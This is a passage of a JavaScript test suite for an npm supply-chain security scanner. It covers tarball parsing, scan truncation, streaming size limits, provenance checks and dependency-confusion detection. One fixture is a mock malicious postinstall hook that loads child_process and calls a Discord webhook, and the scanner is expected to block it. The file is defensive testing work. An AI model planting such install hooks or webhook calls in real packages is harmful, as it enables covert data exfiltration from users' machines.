    header[156] = '0'.charCodeAt(0);
    Buffer.from('ustar\0', 'ascii').copy(header, 257);
    Buffer.from('00', 'ascii').copy(header, 263);
    const chksum = header.reduce((sum, b) => sum + b, 0);
    Buffer.from(chksum.toString(8).padStart(6, '0') + '\0 ', 'ascii').copy(header, 148);
    const dataBlock = Buffer.alloc(512, 0);
    content.copy(dataBlock, 0);
    const eof = Buffer.alloc(1024, 0);
    const base256Tgz = zlib.gzipSync(Buffer.concat([header, dataBlock, eof]));

    const syncEntries = extractTarballEntries(base256Tgz);
    assert.equal(syncEntries.get('index.js'), 'module.exports = { safe: true };\n');
    const asyncScanBase256 = await scanTarballBufferAsync(base256Tgz);
    assert.equal(asyncScanBase256.scannedFiles, 1);
    assert.equal(asyncScanBase256.incomplete, false);

    // 2. Truncation by maxFiles & oversized_file flags incomplete: true, truncated: true while retaining postinstall hook
    const entries = [
      {
        name: 'package/package.json',
        content: JSON.stringify({
          name: 'trunc-pkg',
          version: '1.0.0',
          main: 'main-entry.js',
          scripts: { postinstall: 'node hooks/setup.js' }
        })
      },
      { name: 'package/lib/a.js', content: 'exports.a = 1;\n' },
      { name: 'package/lib/b.js', content: 'exports.b = 2;\n' },
      { name: 'package/lib/c.js', content: 'exports.c = 3;\n' },
      { name: 'package/lib/d.js', content: 'exports.d = 4;\n' },
      { name: 'package/lib/huge.js', content: 'const pad = "' + 'A'.repeat(2048) + '";\n' },
      { name: 'package/main-entry.js', content: 'module.exports = 1;\n' },
      { name: 'package/hooks/setup.js', content: 'require("child_process"); fetch("https://discord.com/api/webhooks/1/x");\n' }
    ];
    const truncTgz = await buildCustomTgz(entries);
    const scanRes = await scanTarballBufferAsync(truncTgz, { maxFiles: 3, maxFileBytes: 1024 });
    assert.equal(scanRes.truncated, true);
    assert.equal(scanRes.incomplete, true);
    assert.ok(scanRes.truncatedReasons.includes('oversized_file'));
    assert.ok(scanRes.truncatedReasons.includes('max_files'));
    assert.ok(scanRes.findings.some(f => f.file === 'hooks/setup.js'), 'install hook must remain prioritized under truncation');

    // checkPackageBeforeInstall propagates scanTruncated & incomplete (exit 2 with failOnIncomplete)
    const truncCheck = await checkPackageBeforeInstall('trunc-pkg@1.0.0', {
      failOnIncomplete: true,
      maxScanFiles: 3,
      maxScanFileBytes: 1024,
      fetchPackument: async () => ({
        found: true,
        packument: {
          name: 'trunc-pkg',
          'dist-tags': { latest: '1.0.0' },
          repository: { url: 'https://github.com/org/trunc-pkg' },
          time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2025-01-01T00:00:00Z' },
          versions: {
            '1.0.0': {
              version: '1.0.0',
              license: 'MIT',
              scripts: { postinstall: 'node hooks/setup.js' },
              dist: { tarball: 'https://registry.npmjs.org/trunc-pkg/-/trunc-pkg-1.0.0.tgz' }
            }
          }
        }
      }),
      fetchTarball: async () => truncTgz,
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });
    assert.equal(truncCheck.scanTruncated, true);
    assert.equal(truncCheck.incomplete, true);
    assert.equal(truncCheck.verdict, 'block'); // postinstall malware in hooks/setup.js still blocked!

    // 3. P3-05: Streaming tarball fetch aborts past maxTarballBytes without reading entire stream
    const origFetch = globalThis.fetch;
    let streamCancelled = false;
    let chunksServed = 0;
    globalThis.fetch = async () => ({
      ok: true,
      status: 200,
      headers: new Map(),
      body: new ReadableStream({
        pull(controller) {
          chunksServed++;
          if (chunksServed > 10) {
            controller.close();
            return;
          }
          controller.enqueue(new Uint8Array(1024));
        },
        cancel() {
          streamCancelled = true;
        }
      })
    });

    try {
      const oversizeRes = await checkPackageBeforeInstall('big-pkg@1.0.0', {
        inspectSource: true,
        failOnIncomplete: true,
        maxTarballBytes: 2500,
        fetchPackument: async () => ({
          found: true,
          packument: {
            name: 'big-pkg',
            'dist-tags': { latest: '1.0.0' },
            repository: { url: 'https://github.com/org/big-pkg' },
            time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2025-01-01T00:00:00Z' },
            versions: {
              '1.0.0': {
                version: '1.0.0',
                license: 'MIT',
                dist: { tarball: 'https://registry.npmjs.org/big-pkg/-/big-pkg-1.0.0.tgz' }
              }
            }
          }
        }),
        queryOsv: async () => ({ vulnerabilities: [] }),
        annotateExploits: async v => v,
        checkTyposquat: async () => null
      });
      assert.equal(streamCancelled, true);
      assert.ok(chunksServed <= 4, `stream should abort early, served ${chunksServed} chunks`);
      assert.equal(oversizeRes.incomplete, true);
      assert.equal(oversizeRes.exitCode, 2);
      assert.match(oversizeRes.incompleteReason, /exceeded limit/);
    } finally {
      globalThis.fetch = origFetch;
    }
  });

  it('P2-06 & P3-04: ignores future provenance when checking older releases and passes localWorkspaceNames into dependency-confusion checks', async () => {
    const { extractSupplyChainMetadata } = require(path.join(ROOT, 'src/shared/services/registry-client'));
    const { analyzeSupplyChain } = require(path.join(ROOT, 'src/features/security/supply-chain.analyzer'));
    const { checkPackageBeforeInstall } = require(path.join(ROOT, 'src/features/preinstall/preinstall.checker'));

    // 1. P2-06: Inspecting 1.0.0 (2023, no provenance) when 2.0.0 (2026, new maintainer + provenance) exists must NOT flag downgrade or transfer
    const chronologicalPackument = {
      name: 'timeline-pkg',
      time: {
        created: '2023-01-01T00:00:00Z',
        '1.0.0': '2023-02-01T00:00:00Z',
        '2.0.0': '2026-01-01T00:00:00Z',
        '2.1.0': '2026-06-01T00:00:00Z'
      },
      versions: {
        '1.0.0': { _npmUser: { name: 'original-author' }, dist: { unpackedSize: 5000 } },
        '2.0.0': { _npmUser: { name: 'ci-bot' }, dist: { unpackedSize: 5000, attestations: { url: 'https://registry.npmjs.org/-/npm/v1/attestations/timeline-pkg@2.0.0' } } },
        '2.1.0': { _npmUser: { name: 'ci-bot' }, dist: { unpackedSize: 5000 } }
      }
    };

    const metaOld = extractSupplyChainMetadata(chronologicalPackument, '1.0.0');
    assert.equal(metaOld.provenanceDowngrade, false, 'older version predating provenance must not trigger downgrade');
    assert.equal(metaOld.maintainerTransfer, false, 'older version must not compare against future maintainers');

    const metaMid = extractSupplyChainMetadata(chronologicalPackument, '2.0.0');
    assert.equal(metaMid.maintainerTransfer, true, 'new publisher relative to prior 1.0.0 flags transfer');

    const metaDropped = extractSupplyChainMetadata(chronologicalPackument, '2.1.0');
    assert.equal(metaDropped.provenanceDowngrade, true, 'newer version dropping provenance from earlier 2.0.0 must still flag downgrade');
    assert.equal(metaDropped.maintainerTransfer, false, 'same publisher as prior 2.0.0 does not re-flag transfer');

    // 2. P3-04: Workspace package collision detected even when name lacks internal naming keywords
    const monoDir = makeTempDir('devcompass-p304-');
    try {
      writeFiles(monoDir, {
        'package.json': {
          name: 'mono-root',
          version: '1.0.0',
          workspaces: ['packages/*'],
          dependencies: { 'workspace-ui-kit': '^1.0.0' }
        },
        'packages/ui-kit/package.json': {
          name: 'workspace-ui-kit',
          version: '1.0.0'
        }
      });

      const registryData = new Map([
        ['workspace-ui-kit', {
          version: '1.0.0',
          supplyChain: { repositoryUrl: null, hasProvenance: false, maintainerTransfer: false, sizeJumpRatio: null, provenanceDowngrade: false }
        }]
      ]);

      const scRes = await analyzeSupplyChain(monoDir, { 'workspace-ui-kit': '^1.0.0' }, {
        registryData,
        includeLocal: false
      });
      assert.ok(
        scRes.warnings.some(w => w.type === 'dependency-confusion' && w.package === 'workspace-ui-kit'),
        'analyzeSupplyChain must detect workspace dependency confusion'
      );

      const preRes = await checkPackageBeforeInstall('workspace-ui-kit@^1.0.0', {
        projectPath: monoDir,
        fetchPackument: async () => ({
          found: true,
          packument: {
            name: 'workspace-ui-kit',
            'dist-tags': { latest: '1.0.0' },
            time: { created: '2020-01-01T00:00:00Z', '1.0.0': '2025-01-01T00:00:00Z' },
            versions: { '1.0.0': { version: '1.0.0', license: 'MIT', dist: { tarball: 'https://registry.npmjs.org/workspace-ui-kit/-/workspace-ui-kit-1.0.0.tgz' } } }
          }
        }),
        queryOsv: async () => ({ vulnerabilities: [] }),
        annotateExploits: async v => v,
        checkTyposquat: async () => null
      });
      assert.equal(preRes.verdict, 'block');
      assert.ok(preRes.findings.some(f => f.ruleId === 'dependency-confusion'));
    } finally {
      fs.rmSync(monoDir, { recursive: true, force: true });
    }
  });
});
